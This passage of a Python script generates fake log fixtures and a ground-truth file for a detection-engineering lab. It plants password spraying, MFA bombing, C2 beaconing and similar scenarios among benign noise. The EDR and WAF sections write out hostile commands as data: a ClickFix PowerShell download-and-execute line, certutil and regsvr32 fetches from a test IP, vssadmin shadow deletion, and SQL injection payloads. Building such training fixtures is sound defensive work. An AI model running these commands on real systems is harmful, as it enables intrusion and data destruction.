"""Generate the FAKE log fixtures for the detection-signals lab (deterministic).

One JSONL file per log source. Each file holds one day (2026-11-03, UTC) of benign
noise, some "tricky benign" look-alikes, and the planted attack scenarios (23 original,
one per attack on the first infographic) plus 14 more added in Dec 2026 (AI-era threats and the
attack-types taxonomy: 37 in all). Some sources also hold history days, because a
baseline needs history (lateral movement, DLP, database audit).

Everything is fake:
- public IPs come from the documentation ranges 192.0.2.0/24, 198.51.100.0/24 and
  203.0.113.0/24 (RFC 5737); internal hosts use 10.20.0.0/16;
- ASNs come from the documentation ranges 64496-64511 and 65536-65551 (RFC 5398);
- domains end in example.com / example.net / example.org / .example (RFC 2606);
- users are first names @example.com; the AWS account is 111122223333 (the AWS docs ID);
- CVE IDs are CVE-2099-xxxx, phone numbers are 555-01xx.

Run from the repo root:
    .venv/Scripts/python cheat-sheets/labs/detection-signals/make_fixtures.py
It rewrites fixtures/*.jsonl and fixtures/ground_truth.json. A test checks that the
committed files equal a fresh run, so the data never drifts silently.
"""

from __future__ import annotations

import base64
import hashlib
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

HERE = Path(__file__).resolve().parent
FIXTURES = HERE / "fixtures"
SEED = 20261103
DAY = datetime(2026, 11, 3, tzinfo=timezone.utc)  # a Tuesday

# source key -> (file name, what it stands for in real life)
SOURCES: dict[str, tuple[str, str]] = {
    "idp": ("idp_signins.jsonl", "IdP sign-in + directory audit (Entra ID SigninLogs/AuditLogs, Okta System Log)"),
    "edr": ("edr_process.jsonl", "EDR telemetry: process, file, registry, logon, memory, network (Defender for Endpoint, CrowdStrike, Sysmon + 4624)"),
    "dns": ("dns.jsonl", "DNS resolver query logs (Windows DNS analytic log, Infoblox, Route 53 Resolver, Zeek dns.log)"),
    "netflow": ("netflow.jsonl", "Flow / NDR connection logs (Zeek conn.log, VPC Flow Logs, NDR)"),
    "waf": ("waf.jsonl", "WAF / CDN access logs (AWS WAF, Azure Front Door, Cloudflare, F5)"),
    "api": ("api_gateway.jsonl", "API gateway access logs (Apigee, Kong, AWS API Gateway, APIM)"),
    "cloud": ("cloud_audit.jsonl", "Cloud control-plane audit (CloudTrail, Azure Activity Log, GCP Audit Logs)"),
    "edge": ("edge_appliance.jsonl", "VPN / firewall appliance syslog (IPS, admin, config, account events)"),
    "ci": ("ci.jsonl", "CI/CD build logs (dependency and provenance verification steps)"),
    "agent": ("agent_tools.jsonl", "AI agent traces: plan, reads, tool calls (agent gateway / MCP gateway logs)"),
    "helpdesk": ("helpdesk_calls.jsonl", "Help-desk ticket and call records (ITSM)"),
    "dlp": ("dlp.jsonl", "DLP / CASB data-movement events (Purview, Netskope, endpoint DLP)"),
    "email": ("email_clicks.jsonl", "Email security: URL clicks + message verdicts (Defender for Office 365 UrlClickEvents/EmailEvents, Proofpoint TAP)"),
    "db": ("db_audit.jsonl", "Database audit / DAM (Oracle Unified Audit + a DAM tool for row counts)"),
    # Added in the Dec 2026 extension (AI-era threats and the attack-types taxonomy):
    "payments": ("payments.jsonl", "Finance / ERP payment and vendor-master audit (SAP, Oracle EBS AP, treasury platforms)"),
    "calls": ("call_records.jsonl", "Call and meeting records (Teams/Zoom call records, PBX CDRs)"),
    "mlops": ("mlops_audit.jsonl", "ML pipeline, dataset and model-registry audit (MLflow, SageMaker, Vertex AI, Azure ML, DVC)"),
    "inference": ("inference_api.jsonl", "Model inference API / AI gateway logs (Bedrock, Azure OpenAI, Vertex endpoints, LLM gateways)"),
}

NAMES = ["ana", "ben", "chen", "dara", "eli", "fatima", "goran", "hana", "ivan", "jo", "kofi", "lena",
         "marco", "nina", "omar", "priya", "quinn", "rosa", "sam", "tomas", "uma", "vik", "wen", "xavi",
         "yara", "zane", "li", "olga", "ravi", "meera"]
USERS = [f"{n}@example.com" for n in NAMES]
CORP_IP, CORP_ASN = "192.0.2.10", 64500
HOME_ASN = 64501
COUNTRY = "XA"  # user-assigned ISO code: fake "home" country
UA_BROWSER = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0"
UA_MOBILE = "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1) Mobile/15E148"


def home_ip(user: str) -> str:
    return f"198.51.100.{20 + NAMES.index(user.split('@')[0])}"


def at(h: int, m: int = 0, s: int = 0, day: int = 0) -> datetime:
    return DAY + timedelta(days=day, hours=h, minutes=m, seconds=s)


def iso(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%SZ")


class Builder:
    def __init__(self) -> None:
        self.rng = random.Random(SEED)
        self.rows: dict[str, list[dict]] = {k: [] for k in SOURCES}
        self._sid = 0

    def add(self, _source: str, _ts: datetime, /, plant: str | None = None, **fields) -> None:
        self.rows[_source].append({"_ts": _ts, "_plant": plant, **fields})

    def session(self) -> str:
        self._sid += 1
        return f"sid-{self._sid:04d}"

    def rand_time(self, h0: int, h1: int) -> datetime:
        return DAY + timedelta(seconds=self.rng.randint(h0 * 3600, h1 * 3600 - 1))

    def finish(self) -> tuple[dict[str, list[dict]], dict[str, dict]]:
        datasets: dict[str, list[dict]] = {}
        truth: dict[str, dict] = {}
        for src, rows in self.rows.items():
            ordered = sorted(enumerate(rows), key=lambda p: (p[1]["_ts"], p[0]))
            out = []
            for i, (_, row) in enumerate(ordered, 1):
                row = dict(row)
                plant = row.pop("_plant")
                ev = {"id": f"{src}-{i:05d}", "ts": iso(row.pop("_ts")), **row}
                out.append(ev)
                if plant:
                    t = truth.setdefault(plant, {"sources": [], "event_ids": []})
                    if src not in t["sources"]:
                        t["sources"].append(src)
                    t["event_ids"].append(ev["id"])
            datasets[src] = out
        return datasets, dict(sorted(truth.items()))


# ------------------------------------------------------------------ identity provider
def gen_idp(b: Builder) -> None:
    r = b.rng
    # History: last 7 days, one office and one home sign-in per user (the UEBA-style baseline).
    for d in range(-7, 0):
        for user in USERS:
            for ip, asn in ((CORP_IP, CORP_ASN), (home_ip(user), HOME_ASN)):
                b.add("idp", at(r.randint(7, 19), r.randint(0, 59), day=d), event_type="signin", user=user,
                      src_ip=ip, asn=asn, country=COUNTRY, result="success", error=None, auth="password+mfa",
                      user_agent=UA_BROWSER, session_id=b.session(), app="Office 365",
                      device_id=f"dev-{user.split('@')[0]}")
    for user in USERS:
        name = user.split("@")[0]
        for _ in range(r.randint(3, 5)):
            t0 = b.rand_time(7, 19)
            ip, asn = (CORP_IP, CORP_ASN) if r.random() < 0.7 else (home_ip(user), HOME_ASN)
            if r.random() < 0.12:  # a typo first
                b.add("idp", t0 - timedelta(seconds=40), event_type="signin", user=user, src_ip=ip, asn=asn,
                      country=COUNTRY, result="failure", error="invalid_password", auth="password",
                      user_agent=UA_BROWSER, session_id=None, app="Office 365")
            sid = b.session()
            b.add("idp", t0 - timedelta(seconds=10), event_type="mfa_challenge", user=user, src_ip=ip, asn=asn,
                  country=COUNTRY, result="approved", method="push", session_id=None)
            b.add("idp", t0, event_type="signin", user=user, src_ip=ip, asn=asn, country=COUNTRY, result="success",
                  error=None, auth="password+mfa", user_agent=UA_BROWSER, session_id=sid, app="Office 365",
                  device_id=f"dev-{name}")
            for k in range(r.randint(0, 2)):
                b.add("idp", t0 + timedelta(minutes=50 * (k + 1)), event_type="signin", user=user, src_ip=ip,
                      asn=asn, country=COUNTRY, result="success", error=None, auth="token", user_agent=UA_BROWSER,
                      session_id=sid, app="Office 365", device_id=f"dev-{name}")

    # Tricky benign 1: password-expiry morning, 6 users fail once each from the office NAT.
    for i, name in enumerate(["ben", "chen", "dara", "eli", "goran", "hana"]):
        b.add("idp", at(8, 1 + i), event_type="signin", user=f"{name}@example.com", src_ip=CORP_IP, asn=CORP_ASN,
              country=COUNTRY, result="failure", error="password_expired", auth="password", user_agent=UA_BROWSER,
              session_id=None, app="Office 365")
    # Tricky benign 2: one MFA timeout, then approve (the user was slow).
    b.add("idp", at(9, 30), event_type="mfa_challenge", user="omar@example.com", src_ip=CORP_IP, asn=CORP_ASN,
          country=COUNTRY, result="timeout", method="push", session_id=None)
    b.add("idp", at(9, 31), event_type="mfa_challenge", user="omar@example.com", src_ip=CORP_IP, asn=CORP_ASN,
          country=COUNTRY, result="approved", method="push", session_id=None)
    # Tricky benign 3: phone switches from Wi-Fi to mobile data; same session, new IP, SAME ASN.
    sid = b.session()
    b.add("idp", at(8, 40), event_type="signin", user="nina@example.com", src_ip=home_ip("nina@example.com"),
          asn=HOME_ASN, country=COUNTRY, result="success", error=None, auth="password+mfa", user_agent=UA_MOBILE,
          session_id=sid, app="Outlook Mobile", device_id="dev-nina-phone")
    b.add("idp", at(9, 55), event_type="signin", user="nina@example.com", src_ip="198.51.100.99", asn=HOME_ASN,
          country=COUNTRY, result="success", error=None, auth="token", user_agent=UA_MOBILE, session_id=sid,
          app="Outlook Mobile", device_id="dev-nina-phone")
    # Tricky benign 4: traveller signs in fresh, with MFA, from a hotel (new ASN, new session).
    b.add("idp", at(18, 20), event_type="signin", user="tomas@example.com", src_ip="192.0.2.150", asn=64502,
          country="XB", result="success", error=None, auth="password+mfa", user_agent=UA_BROWSER,
          session_id=b.session(), app="Office 365", device_id="dev-tomas")
    # Benign consents: verified apps, or low-risk scopes only.
    for t, user, app, verified, scopes in [
        (at(9, 12), "rosa@example.com", "Calendar Sync", True, ["User.Read", "Calendars.Read"]),
        (at(11, 3), "vik@example.com", "Team Lunch Poll", False, ["User.Read"]),
        (at(14, 44), "jo@example.com", "Docs Signer", True, ["User.Read", "Files.Read.All", "offline_access"]),
    ]:
        b.add("idp", t, event_type="consent_grant", user=user, src_ip=CORP_IP, asn=CORP_ASN, country=COUNTRY,
              app=app, app_publisher_verified=verified, multi_tenant=True, scopes=scopes, consent_type="user")

    # ---- PLANT: password spraying (one source, 14 users, one try each, low and slow)
    for i, name in enumerate(["ben", "chen", "dara", "eli", "fatima", "goran", "hana", "ivan", "jo", "kofi",
                              "lena", "nina", "rosa", "xavi"]):
        b.add("idp", at(13, 2 * i, 7), plant="password_spraying", event_type="signin", user=f"{name}@example.com",
              src_ip="203.0.113.50", asn=64510, country="XC", result="failure", error="invalid_password",
              auth="password", user_agent=UA_BROWSER, session_id=None, app="Office 365")
    # ---- PLANT: credential stuffing (3 rotating IPs, one tool UA, many unknown users, 2 hits)
    real = ["wen", "zane", "uma", "vik", "yara", "quinn", "rosa", "omar", "lena", "hana", "dara", "chen"]
    for i in range(48):
        ip = f"203.0.113.{70 + i % 3}"
        if i % 4 == 0:
            name = real[i // 4]
            user, err = f"{name}@example.com", "invalid_password"
            res = "success" if name in ("wen", "zane") else "failure"
            err = None if res == "success" else err
        else:
            user, res, err = f"user{1000 + i}@example.com", "failure", "unknown_user"
        b.add("idp", at(15, 0, 7 * i), plant="credential_stuffing", event_type="signin", user=user, src_ip=ip,
              asn=65540, country="XD", result=res, error=err, auth="password", user_agent="okhttp/4.9.3",
              session_id=b.session() if res == "success" else None, app="Office 365")
    # ---- PLANT: MFA push bombing (attacker has the password; 7 denies/timeouts, then approve)
    for i, res in enumerate(["denied", "timeout", "denied", "timeout", "timeout", "denied", "timeout"]):
        b.add("idp", at(16, 2 * i), plant="mfa_push_bombing", event_type="mfa_challenge", user="priya@example.com",
              src_ip="203.0.113.81", asn=64511, country="XC", result=res, method="push", session_id=None)
    b.add("idp", at(16, 15), plant="mfa_push_bombing", event_type="mfa_challenge", user="priya@example.com",
          src_ip="203.0.113.81", asn=64511, country="XC", result="approved", method="push", session_id=None)
    b.add("idp", at(16, 15, 20), plant="mfa_push_bombing", event_type="signin", user="priya@example.com",
          src_ip="203.0.113.81", asn=64511, country="XC", result="success", error=None, auth="password+mfa",
          user_agent=UA_BROWSER, session_id=b.session(), app="Office 365", device_id=None)
    # ---- PLANT: session hijacking (token replayed from a new IP + ASN, no re-auth)
    sid = b.session()
    b.add("idp", at(9, 5), event_type="signin", user="marco@example.com", src_ip=CORP_IP, asn=CORP_ASN,
          country=COUNTRY, result="success", error=None, auth="password+mfa", user_agent=UA_BROWSER, session_id=sid,
          app="Office 365", device_id="dev-marco")
    b.add("idp", at(10, 0), event_type="signin", user="marco@example.com", src_ip=CORP_IP, asn=CORP_ASN,
          country=COUNTRY, result="success", error=None, auth="token", user_agent=UA_BROWSER, session_id=sid,
          app="Office 365", device_id="dev-marco")
    b.add("idp", at(11, 42), plant="session_hijacking", event_type="signin", user="marco@example.com",
          src_ip="203.0.113.120", asn=64511, country="XE", result="success", error=None, auth="token",
          user_agent=UA_BROWSER, session_id=sid, app="Office 365", device_id=None)
    # ---- PLANT: OAuth consent abuse (unverified multi-tenant app, high-risk scopes)
    b.add("idp", at(10, 20), plant="oauth_consent_abuse", event_type="consent_grant", user="li@example.com",
          src_ip=home_ip("li@example.com"), asn=HOME_ASN, country=COUNTRY, app="PDF Converter Pro",
          app_publisher_verified=False, multi_tenant=True,
          scopes=["User.Read", "Mail.Read", "Files.ReadWrite.All", "offline_access"], consent_type="user")
    # ---- PLANT: spearphishing (AiTM-style: interactive sign-in from a new ASN after a click)
    b.add("idp", at(11, 6), plant="spearphishing", event_type="signin", user="ana@example.com",
          src_ip="203.0.113.140", asn=65541, country="XF", result="success", error=None, auth="password+mfa",
          user_agent=UA_BROWSER, session_id=b.session(), app="Office 365", device_id=None)
    # ---- PLANT: vishing before MFA reset (IdP half: reset, new device, sign-in)
    b.add("idp", at(14, 9), plant="vishing_mfa_reset", event_type="mfa_method_reset", user="sam@example.com",
          actor="hd.agent3@example.com", src_ip=CORP_IP, asn=CORP_ASN, country=COUNTRY)
    b.add("idp", at(14, 16), plant="vishing_mfa_reset", event_type="device_registered", user="sam@example.com",
          src_ip="203.0.113.160", asn=64511, country="XC", device_id="dev-unknown-7731")
    b.add("idp", at(14, 17), plant="vishing_mfa_reset", event_type="signin", user="sam@example.com",
          src_ip="203.0.113.160", asn=64511, country="XC", result="success", error=None, auth="password+mfa",
          user_agent=UA_BROWSER, session_id=b.session(), app="Office 365", device_id="dev-unknown-7731")
    # Benign MFA reset (lost phone), properly verified, new phone used from the office.
    b.add("idp", at(10, 35), event_type="mfa_method_reset", user="yara@example.com", actor="hd.agent1@example.com",
          src_ip=CORP_IP, asn=CORP_ASN, country=COUNTRY)
    b.add("idp", at(10, 50), event_type="device_registered", user="yara@example.com", src_ip=CORP_IP, asn=CORP_ASN,
          country=COUNTRY, device_id="dev-yara-newphone")


def gen_helpdesk(b: Builder) -> None:
    r = b.rng
    for i in range(10):
        name = r.choice(["ben", "eli", "hana", "jo", "lena", "quinn", "uma", "wen"])
        b.add("helpdesk", b.rand_time(8, 18), call_id=f"call-{100 + i}", claimed_user=f"{name}@example.com",
              caller_number=f"+1-555-01{10 + i:02d}", request=r.choice(["password_reset", "printer", "vpn_help"]),
              callback_verified=True, agent=f"hd.agent{1 + i % 3}@example.com")
    b.add("helpdesk", at(10, 30), call_id="call-200", claimed_user="yara@example.com", caller_number="+1-555-0131",
          request="mfa_reset", callback_verified=True, agent="hd.agent1@example.com")
    # ---- PLANT: vishing (caller claims to be a travelling VP, number not in the directory)
    b.add("helpdesk", at(14, 2), plant="vishing_mfa_reset", call_id="call-201", claimed_user="sam@example.com",
          caller_number="+1-555-0142", request="mfa_reset", callback_verified=False,
          agent="hd.agent3@example.com", note="caller says he is travelling and his phone was stolen; urgent")


def gen_email(b: Builder) -> None:
    r = b.rng
    benign_urls = ["https://intranet.example.com/news", "https://hr.example.com/benefits",
                   "https://news.example.org/daily", "https://docs.example.com/wiki/onboarding"]
    eligible = [u for u in USERS if u.split("@")[0] not in {"ana", "priya", "marco", "sam", "tomas"}]
    for i in range(30):
        b.add("email", b.rand_time(8, 18), user=r.choice(eligible), url=r.choice(benign_urls),
              sender_domain=r.choice(["example.com", "example.org"]), first_time_sender=False, verdict="clean",
              action="allowed")
    # ---- PLANT: spearphishing click (lure from a first-time sender, look-alike login page)
    b.add("email", at(11, 0), plant="spearphishing", user="ana@example.com",
          url="https://sso-portal.example.net/session/verify?u=ana", sender_domain="payroll-notice.example.org",
          first_time_sender=True, verdict="unknown", action="allowed")


# ------------------------------------------------------------------ endpoint (EDR)
HOSTS = [f"WS-{i:03d}" for i in range(1, 21)]


def proc(b: Builder, ts, host, user, parent, image, cmd, plant=None):
    b.add("edr", ts, plant=plant, event_type="process", host=host, user=user, parent_image=parent, image=image,
          command_line=cmd)


def gen_edr(b: Builder) -> None:
    r = b.rng
    normal = [("explorer.exe", "chrome.exe", "chrome.exe"), ("explorer.exe", "outlook.exe", "outlook.exe"),
              ("explorer.exe", "teams.exe", "teams.exe"), ("explorer.exe", "notepad.exe", "notepad.exe notes.txt"),
              ("explorer.exe", "powershell.exe", "powershell.exe"), ("services.exe", "svchost.exe", "svchost.exe -k netsvcs"),
              ("explorer.exe", "cmd.exe", "cmd.exe /c ipconfig /all"), ("explorer.exe", "excel.exe", "excel.exe report.xlsx")]
    for host in HOSTS:
        user = NAMES[HOSTS.index(host)]
        for _ in range(8):
            parent, image, cmd = r.choice(normal)
            proc(b, b.rand_time(7, 19), host, user, parent, image, cmd)
        b.add("edr", b.rand_time(8, 18), event_type="registry", host=host, user=user, action="set",
              key=r"HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU\a",
              value=r.choice(["notepad\\1", "cmd\\1", "\\\\fs01\\share\\1", "calc\\1"]))
    # Tricky benign: admin tools with harmless arguments; IIS compiling ASP.NET pages.
    proc(b, at(9, 14), "WS-019", "it.ops2", "cmd.exe", "certutil.exe", "certutil.exe -hashfile setup.iso SHA256")
    proc(b, at(10, 2), "WS-005", "eli", "control.exe", "rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL desk.cpl")
    proc(b, at(11, 30), "WS-008", "hana", "msiexec.exe", "regsvr32.exe", r"regsvr32.exe /s C:\Program Files\Vendor\addin.dll")
    proc(b, at(8, 55), "SRV-WEB01", "IIS APPPOOL\\shop", "w3wp.exe", "csc.exe", "csc.exe /noconfig @temp.cmdline")
    proc(b, at(9, 20), "SRV-APP02", "tomcat", "java", "java", "java -jar app.jar --health")
    # Tricky benign: backup agent writes 150 files in a minute (no extension change).
    for i in range(150):
        b.add("edr", at(1, 0, int(i * 0.4)), event_type="file", host="SRV-FS01", user="SYSTEM",
              image=r"C:\Program Files\BackupAgent\agent.exe", action="write",
              path=f"D:\\backup\\2026-11-03\\file{i:04d}.bak", old_path=None)
    # Tricky benign: a user renames a few files.
    for i in range(4):
        b.add("edr", at(15, 10, i * 5), event_type="file", host="WS-007", user="goran", image="explorer.exe",
              action="rename", path=f"C:\\Users\\goran\\notes{i}.md", old_path=f"C:\\Users\\goran\\notes{i}.txt")

    # Logons: 7 days of history for admin pairs, then today.
    pairs = [("svc_backup", "SRV-BKP01", "SRV-FS01"), ("svc_backup", "SRV-BKP01", "SRV-SQL01"),
             ("it.ops1", "WS-018", "SRV-WEB01"), ("it.ops1", "WS-018", "SRV-APP02"), ("it.ops1", "WS-018", "DC01"),
             ("dba_meera", "WS-030", "SRV-SQL01")]
    for d in range(-7, 1):
        for acct, src, dst in pairs:
            b.add("edr", at(1 if acct == "svc_backup" else 10, r.randint(0, 50), day=d), event_type="logon",
                  host=dst, account=acct, src_host=src, logon_type=3, is_admin=True, result="success")
    # Tricky benign (expected false positive): a new IT admin's first day.
    for i, dst in enumerate(["SRV-APP02", "SRV-WEB01"]):
        b.add("edr", at(10, 5 + 7 * i), event_type="logon", host=dst, account="it.ops2", src_host="WS-019",
              logon_type=10, is_admin=True, result="success")

    # ---- PLANT: ClickFix (fake CAPTCHA -> Win+R -> paste -> Enter)
    lure = ('powershell -w hidden -nop -c "iex (iwr -useb https://verify-human.example.net/c.txt)" '
            "# I am not a robot - Verification ID: 4821")
    b.add("edr", at(12, 30), plant="clickfix", event_type="registry", host="WS-011", user="kofi", action="set",
          key=r"HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU\b", value=lure + "\\1")
    proc(b, at(12, 30, 2), "WS-011", "kofi", "explorer.exe", "powershell.exe", lure, plant="clickfix")
    proc(b, at(12, 30, 9), "WS-011", "kofi", "powershell.exe", "upd.exe",
         r"C:\Users\kofi\AppData\Local\Temp\upd.exe", plant="clickfix")
    # ---- PLANT: web shell (IIS worker and Tomcat JVM spawn shells)
    proc(b, at(17, 20), "SRV-WEB01", "IIS APPPOOL\\shop", "w3wp.exe", "cmd.exe", "cmd.exe /c whoami", plant="web_shell")
    proc(b, at(17, 21), "SRV-WEB01", "IIS APPPOOL\\shop", "w3wp.exe", "cmd.exe", "cmd.exe /c net user", plant="web_shell")
    proc(b, at(17, 40), "SRV-APP02", "tomcat", "java", "sh", "/bin/sh -c id", plant="web_shell")
    # ---- PLANT: LOLBin abuse (certutil download, regsvr32 scriptlet)
    proc(b, at(18, 5), "WS-016", "quinn", "cmd.exe", "certutil.exe",
         r"certutil.exe -urlcache -split -f http://203.0.113.33/a.png C:\Users\Public\a.exe", plant="lolbin_abuse")
    proc(b, at(18, 6), "WS-016", "quinn", "cmd.exe", "regsvr32.exe",
         "regsvr32.exe /s /n /u /i:http://203.0.113.33/x.sct scrobj.dll", plant="lolbin_abuse")
    # ---- PLANT: lateral movement (stolen svc_backup used from a workstation, fan-out)
    for i, dst in enumerate(["SRV-FS01", "SRV-SQL01", "DC01"]):
        b.add("edr", at(20, 10 + 6 * i), plant="lateral_movement", event_type="logon", host=dst,
              account="svc_backup", src_host="WS-007", logon_type=3, is_admin=True, result="success")
    # ---- PLANT: ransomware (shadow copies deleted, then mass renames to one new extension)
    proc(b, at(21, 0), "SRV-FS01", "svc_backup", r"C:\ProgramData\syshelper.exe", "vssadmin.exe",
         "vssadmin.exe delete shadows /all /quiet", plant="ransomware")
    for i in range(120):
        p = f"D:\\shares\\finance\\doc{i:04d}.docx"
        b.add("edr", at(21, 1, i // 2), plant="ransomware", event_type="file", host="SRV-FS01", user="svc_backup",
              image=r"C:\ProgramData\syshelper.exe", action="rename", path=p + ".lockd", old_path=p)


# ------------------------------------------------------------------ network
def gen_dns(b: Builder) -> None:
    r = b.rng
    names = ["www.example.com", "mail.example.com", "teams.example.net", "cdn.example.org", "updates.example.net",
             "login.example.com", "api.example.com", "img.acme-cdn.example", "static.acme-cdn.example"]
    for _ in range(600):
        b.add("dns", b.rand_time(7, 19), client=f"10.20.1.{r.randint(10, 40)}", query=r.choice(names),
              qtype=r.choice(["A", "AAAA"]), rcode="NOERROR")
    # Tricky benign: antivirus reputation lookups put file hashes in subdomains (allow-listed).
    for i in range(80):
        h = hashlib.md5(f"file-{i}".encode()).hexdigest()
        b.add("dns", b.rand_time(8, 18), client=f"10.20.1.{r.randint(10, 40)}", query=f"{h}.rep.avlookup.example",
              qtype="TXT", rcode="NOERROR")
    # ---- PLANT: DNS tunnelling (base32 chunks of data as subdomains of one domain)
    for i in range(150):
        chunk = base64.b32encode(hashlib.sha256(f"secret-{i}".encode()).digest()[:30]).decode().rstrip("=").lower()
        b.add("dns", at(22, 0, i * 8), plant="dns_tunnelling", client="10.20.1.23",
              query=f"{chunk}.{i:03d}.t.cdn-sync.example", qtype="TXT", rcode="NOERROR")


def gen_netflow(b: Builder) -> None:
    r = b.rng
    dsts = [f"192.0.2.{n}" for n in range(60, 80)] + [f"198.51.100.{n}" for n in range(150, 170)]
    for _ in range(500):
        b.add("netflow", b.rand_time(9, 15), src=f"10.20.1.{r.randint(10, 40)}", dst=r.choice(dsts), dst_port=443,
              proto="tcp", bytes_out=r.randint(400, 90000), bytes_in=r.randint(1000, 900000))
    # Tricky benign: monitoring agent heartbeat, perfectly periodic (allow-listed destination).
    for host in ("10.20.1.11", "10.20.1.12", "10.20.1.13"):
        for k in range(72):
            b.add("netflow", at(9, 0, 3 + k * 300), src=host, dst="198.51.100.10", dst_port=443, proto="tcp",
                  bytes_out=512, bytes_in=256)
    # Tricky benign: chat client keep-alive, periodic-ish but with high jitter.
    t = at(9, 0)
    for _ in range(300):
        t += timedelta(seconds=r.uniform(10, 50))
        b.add("netflow", t, src="10.20.1.14", dst="192.0.2.80", dst_port=443, proto="tcp", bytes_out=300,
              bytes_in=r.randint(200, 5000))
    # ---- PLANT: C2 beaconing (every 60 s +/- 3 s for 3 hours, small, regular sizes)
    t = at(11, 0)
    for _ in range(180):
        t += timedelta(seconds=60 + r.uniform(-3, 3))
        b.add("netflow", t, plant="c2_beaconing", src="10.20.1.31", dst="203.0.113.200", dst_port=443, proto="tcp",
              bytes_out=r.randint(310, 330), bytes_in=r.randint(180, 200))


# ------------------------------------------------------------------ cloud, web and API
def gen_waf(b: Builder) -> None:
    r = b.rng
    paths = ["/", "/products/101", "/products/205", "/cart", "/search?q=red+shoes", "/search?q=O%27Brien+boots",
             "/search?q=select+a+plan", "/search?q=union+station+map", "/login"]
    t = at(9, 0)
    while t < at(12, 0):
        t += timedelta(seconds=r.randint(10, 50))
        p = r.choice(paths)
        status = r.choices([200, 404, 500], [96, 3, 1])[0]
        b.add("waf", t, src_ip=f"198.51.100.{r.randint(100, 140)}", host="shop.example.com",
              method="POST" if p == "/login" else "GET", uri=p, status=status, bytes=r.randint(2000, 40000),
              action="allow", user_agent=UA_BROWSER)
    # Tricky benign: flash sale, many real customers for 4 minutes, all served fine.
    for k in range(120):
        b.add("waf", at(10, 30, 2 * k), src_ip=f"192.0.2.{r.randint(100, 199)}", host="shop.example.com",
              method="GET", uri="/sale", status=200, bytes=r.randint(5000, 20000), action="allow", user_agent=UA_MOBILE)
    # ---- PLANT: SQL injection probing
    payloads = ["/products?id=101%27%20OR%20%271%27%3D%271", "/products?id=101%20UNION%20SELECT%20username,password%20FROM%20users--",
                "/search?q=%27%20AND%20SLEEP(5)--", "/products?id=1%20UNION%20ALL%20SELECT%20table_name%20FROM%20information_schema.tables",
                "/search?q=1%27%3B%20DROP%20TABLE%20orders--", "/products?id=101%20AND%201%3D1",
                "/products?id=101%27%20AND%20%271%27%3D%272"]
    for i, p in enumerate(payloads):
        b.add("waf", at(10, 15, 20 * i), plant="sql_injection", src_ip="203.0.113.66", host="shop.example.com",
              method="GET", uri=p, status=500 if "SLEEP" in p or "UNION" in p else 200, bytes=r.randint(500, 3000),
              action="allow", user_agent="sqlmap-like/1.0")
    # ---- PLANT: DDoS (8-minute HTTP flood from 120 sources, 5xx rises)
    for minute in range(8):
        for k in range(70):
            err_share = min(0.15 + 0.1 * minute, 0.8)
            b.add("waf", at(11, minute, int(k * 60 / 70)), plant="ddos", src_ip=f"203.0.113.{100 + (k * 7 + minute) % 120}",
                  host="shop.example.com", method="GET", uri="/", status=503 if r.random() < err_share else 200,
                  bytes=r.randint(200, 900), action="allow", user_agent=r.choice([UA_BROWSER, UA_MOBILE]))


def gen_api(b: Builder) -> None:
    r = b.rng
    t = at(8, 0)
    while t < at(18, 0):  # partner billing: one call every ~2 minutes from its fixed IP
        t += timedelta(seconds=r.randint(90, 150))
        b.add("api", t, token_id="tok_partner_billing", client_app="billing-sync", src_ip="192.0.2.40", asn=64503,
              method="GET", path=f"/v1/invoices/{r.randint(5000, 5999)}", status=200)
    t = at(8, 0)
    while t < at(18, 0):  # partner logistics: migrates to a new IP at noon, same rate
        t += timedelta(seconds=r.randint(100, 160))
        ip = "192.0.2.41" if t < at(12, 0) else "192.0.2.42"
        b.add("api", t, token_id="tok_partner_logistics", client_app="logistics", src_ip=ip, asn=64504,
              method="POST", path="/v1/shipments", status=201)
    for h in range(8, 18):  # internal reporting job: hourly bursts
        for k in range(20):
            b.add("api", at(h, 5, k), token_id="tok_reporting", client_app="reporting", src_ip="10.20.3.5", asn=None,
                  method="GET", path="/v1/reports/daily", status=200)
    for k in range(300):  # tricky benign: month-end surge from the KNOWN reporting IP
        b.add("api", at(17, 30, k), token_id="tok_reporting", client_app="reporting", src_ip="10.20.3.5", asn=None,
              method="GET", path="/v1/reports/monthly", status=200)
    # ---- PLANT: API token abuse (partner token replayed from a new IP, enumeration surge)
    for k in range(400):
        b.add("api", at(19, 0, int(k * 1.5)), plant="api_token_abuse", token_id="tok_partner_billing",
              client_app="billing-sync", src_ip="203.0.113.150", asn=64510, method="GET",
              path=f"/v1/customers/{10001 + k}", status=200 if k % 10 else 404)


def gen_cloud(b: Builder) -> None:
    r = b.rng
    acct = "111122223333"
    actors = [f"arn:aws:iam::{acct}:user/{n}" for n in ("ci-deployer", "ana.admin", "ops-bot")]
    routine = ["DescribeInstances", "GetObject", "PutObject", "ListBuckets", "AssumeRole", "CreateLogStream",
               "DescribeSecurityGroups", "GetBucketPolicy"]
    for _ in range(150):
        b.add("cloud", b.rand_time(7, 20), provider="aws", actor=r.choice(actors), event_name=r.choice(routine),
              resource=f"arn:aws:s3:::app-assets-{acct}", src_ip=CORP_IP, params={})
    # Tricky benign: public 443 on the load balancer; SSH only from the internal range; org-only bucket policy.
    b.add("cloud", at(9, 40), provider="aws", actor=actors[0], event_name="AuthorizeSecurityGroupIngress",
          resource="sg-0a1b2c3d4e5f60718 (alb-public)", src_ip=CORP_IP,
          params={"ipProtocol": "tcp", "fromPort": 443, "toPort": 443, "cidrIp": "0.0.0.0/0"})
    b.add("cloud", at(9, 45), provider="aws", actor=actors[0], event_name="AuthorizeSecurityGroupIngress",
          resource="sg-0a1b2c3d4e5f60719 (bastion)", src_ip=CORP_IP,
          params={"ipProtocol": "tcp", "fromPort": 22, "toPort": 22, "cidrIp": "10.20.0.0/16"})
    b.add("cloud", at(10, 10), provider="aws", actor=actors[1], event_name="PutBucketPolicy",
          resource=f"arn:aws:s3:::app-assets-{acct}", src_ip=CORP_IP,
          params={"policy": {"Statement": [{"Effect": "Allow", "Principal": "*", "Action": "s3:GetObject",
                                            "Condition": {"StringEquals": {"aws:PrincipalOrgID": "o-exampleorg"}}}]}})
    b.add("cloud", at(12, 0), provider="azure", actor="ana.admin@example.com",
